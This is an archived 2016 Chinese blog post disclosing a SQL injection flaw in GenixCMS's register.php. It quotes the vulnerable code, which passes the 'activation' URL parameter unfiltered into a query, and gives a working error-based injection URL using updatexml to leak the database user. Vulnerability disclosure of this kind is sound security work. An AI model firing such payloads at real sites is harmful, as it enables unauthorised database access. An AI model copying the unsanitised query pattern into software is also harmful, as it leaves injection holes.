---
title: GenixCMS某处SQL注入漏洞
author: Tuuu Nya
blog_name: Tuuu Nya's blog
blog_url: http://www.hackersb.cn/
source_url: http://www.hackersb.cn/shenji/107.html
published_at: '2016-03-22'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- hexo
- hexo-theme
- hexo-blog
- 代码审计
- genixcms
summary: Security researcher
license: 版权归原作者所有
content_hash: sha256:7f9404d590125e25c35a767b632bfedb3c15b48ab4f1a06059acaa5803be9c77
---

> **原文标题**：GenixCMS某处SQL注入漏洞
> **作者 / 博客**：Tuuu Nya（[Tuuu Nya's blog](http://www.hackersb.cn/)）
> **原文链接**：<http://www.hackersb.cn/shenji/107.html>
> **发布日期**：2016-03-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## GenixCMS介绍

GenixCMS一款简单和轻量级的移动商务内容管理系统，官网：<http://genixcms.org/>

## 漏洞原理

程序根目录下的register.php中，第116行到118行：

```
if (isset($_GET['activation'])) {
    # code...
    $usr = Db::result(sprintf("SELECT * FROM `user` WHERE `activation` = '%s' LIMIT 1", $_GET['activation'] ));
```

可以看到直接从网址获取activation并且没有经过任何过滤，直接带入了sql语句查询，故存在sql注入漏洞。

## 漏洞证明

注入payload如下：

`http://genixcms.localhost/register.php?activation=1%27%20and%201=(updatexml(1,concat(0x23,(select%20user()),0x23),1))%23`

![465554565](./images/01.webp)

## TangScan插件

将在官方修复后发布。
